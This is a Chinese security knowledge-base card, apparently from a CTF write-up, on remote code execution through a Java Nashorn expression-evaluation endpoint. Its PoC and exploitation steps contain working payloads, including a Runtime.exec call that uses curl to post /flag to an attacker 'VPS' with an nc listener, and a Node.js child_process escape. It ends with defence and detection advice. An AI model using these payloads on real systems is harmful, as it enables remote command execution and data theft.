---
id: web-java-rce-nashorn-js-expr-eval-getownpropertynames-java-runtime-exec
title: 表达式求值接口经 Object.getOwnPropertyNames(this) 见 java 包确认后端是 Java Nashorn，未做 ClassFilter 时 java.lang.Runtime.getRuntime().exec 直接 RCE
type: scenario
domain: web
path: web/java/rce
technique: nashorn-js-expr-eval-runtime-exec
tags:
- java
- nashorn
- javascript
- scriptengine
- expression-eval
- rce
- fingerprint
- ssti
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T20:57:36+08:00'
  notes: 已对照原文与图16-19核对 Object.getOwnPropertyNames(this) 回显含 java、java.lang.String 返回 [JavaPackage java.lang.String]、Runtime.getRuntime().exec 以 curl -d @/flag 外带；未复跑。
url: /docs/web/java/rce/web-java-rce-nashorn-js-expr-eval-getownpropertynames-java-runtime-exec/
draft: false
kb_aliases:
- Nashorn 表达式求值 RCE
- Object.getOwnPropertyNames(this) 识别 Nashorn
- java.lang.Runtime.getRuntime().exec 表达式注入
- calc.php expr JSON 命令执行
- JS 引擎 java 对象指纹
- ScriptEngine javascript runtime exec
---

## 一句话结论

一个 `POST /calc.php` 接收 JSON `{"target":"/","expr":"..."}` 的表达式计算接口，在服务端把 `expr` 交给脚本引擎求值并回显结果。初看像 Node.js，但用 `Object.getOwnPropertyNames(this).join('::::::')` 枚举全局对象属性会出现 `java`、`javax`、`org` 等包对象，再求值 `java.lang.String` 返回 `[JavaPackage java.lang.String]`，即可确认后端是 Java 的 Nashorn（JDK 自带 JS 引擎，JS 可直接访问 `java.*`）。提交 `java.lang.Runtime.getRuntime().exec('curl VPS -d @/flag')` 即执行系统命令并把 `/flag` 外带。

## 原理

- **求值入口**：接口按 JSON 解析 `expr` 后交给 JS 引擎求值，返回值以 `{"success":200,"result":...}` 回显（如 `expr:"1+1"`）。这类接口常被实现成 `engine.eval(expr)`。
- **Nashorn 的宿主暴露**：Java 8 的 JSR-223 引擎 Nashorn 在脚本顶层 `this` 上直接挂出 `java`、`javax`、`Packages`、`JavaAdapter` 等属性；脚本可写 `java.lang.Runtime.getRuntime().exec(...)` 甚至 `Java.type('java.lang.Runtime')`。Node.js 的全局对象里没有 `java` 包，二者指纹可区分。
- **指纹步骤（原文）**：`Object.getOwnPropertyNames(this).join('::::::')` 的回显列表中出现 `java`（以及 `javax`、`org`、`java.lang.String`、`JavaPackage` 等类名）；`java.lang.String` 求值返回 `[JavaPackage java.lang.String]` → 判为 Java Nashorn。
- **命令执行**：`java.lang.Runtime.getRuntime().exec('curl VPS:8888 -d @/flag')` 在 Nashorn 中合法（默认无 ClassFilter 拦截 java 类访问），返回 `java.lang.UNIXProcess@...` 对象字符串 —— 表明进程已启动；`curl -d @/flag` 把 `/flag` 内容作为 body POST 到攻击者监听端外带。
- **为什么成立**：把用户输入交给通用脚本引擎求值且允许访问宿主 Java 类，等于把 JVM 全能力暴露给表达式；若只做黑名单而不设 ClassFilter 也可被 Java.type/反射绕过（另见库内 Nashorn 黑名单卡）。
- **无回显时**：可读 `Process.getInputStream()` 转字符串塞回 result 字段，或写文件/外带。

## 触发条件

- Java Web 应用用脚本引擎（Nashorn `ScriptEngineManager.getEngineByName("JavaScript")` 等）求值用户可控表达式并返回结果。
- 引擎未启用 ClassFilter（Nashorn 默认无过滤），`java.*` 全局包可用。
- 输入来自 JSON/参数（如 `expr`）直接进入 eval，无严格白名单。
- 目标能出网（curl 外带）或响应可回显命令输出。

## 利用步骤

1. 提交 `{"target":"/","expr":"1+1"}`，若 result 为 `2`（或 `{"result":"2","status":200}`）确认表达式求值点。
2. 指纹：`{"expr":"Object.getOwnPropertyNames(this).join('::::::')"}`，返回列表含 `java`、`javax`、`Packages` 等 → Nashorn；否则看是否 Node（无 java）。
3. 确认 Java 包引用：`{"expr":"java.lang.String"}` → `[JavaPackage java.lang.String]`。
4. 执行外带：`{"expr":"java.lang.Runtime.getRuntime().exec('curl VPS:8888 -d @/flag')"}`，VPS 上 `nc -lvp 8888` 收到 POST body 为 flag 内容。

## PoC

```http
POST /calc.php HTTP/1.1
Host: target
Content-Type: application/json
Content-Length: 96

{"target":"/","expr":"java.lang.Runtime.getRuntime().exec('curl VPS:8888 -d @/flag')"}
```

```text
# 指纹请求与回显
{"target":"/","expr":"Object.getOwnPropertyNames(this).join('::::::')"}
→ {"result":"arguments:::::...:::::java:::::javax:::::org:::::...","status":200}
{"target":"/","expr":"java.lang.String"}
→ {"result":"[JavaPackage java.lang.String]","status":200}
```

## 变体与关联

- Nashorn 带黑名单/ClassFilter 时的绕过：`Java.type` 直接引 `java.nio.file.Files` 读文件见 [[web-java-rce-nashorn-java-type-blacklist-file-read]]；ClassFilter 嵌套新建 ScriptEngine 绕过见 [[web-java-rce-nashorn-jep202-classfilter-nested-engine-bypass]]；Unicode 注释差分绕过见 [[web-java-rce-nashorn-blacklist-round2-unicode-comment-parser-differential]]。
- 若后端确是 Node.js 引擎：`this.constructor.constructor('return process')().mainModule.require('child_process').execSync(...)`，指纹枚举里无 `java`。
- 同类 ScriptEngine.eval 直通用户输入的单点卡：[[web-java-expression-scriptengine-isjson-eval]] 等。
- 无出网时：exec 的 Process 读 InputStream、写茶壶到 webroot、或用 Runtime 其它 API 读 flag 并拼进 result。

## 检测与防御

- 禁止 `engine.eval(用户输入)`；需要算术/规则表达式时用自研表达式解析或受限 DSL（白名单变量与操作符）。
- 若必须 Nashorn：通过 `-Dnashorn.args=--no-java`/ClassFilter 仅允许必要类（禁 java/Packages/Runtime/Java.type），并去掉 `this` 的宿主可见性。
- 检测：expr 中出现 `java.`、`Packages`、`Java.type`、`Runtime`、`getOwnPropertyNames`、`exec(`；calc 类接口出现非算式输入；进程外连 curl 行为。
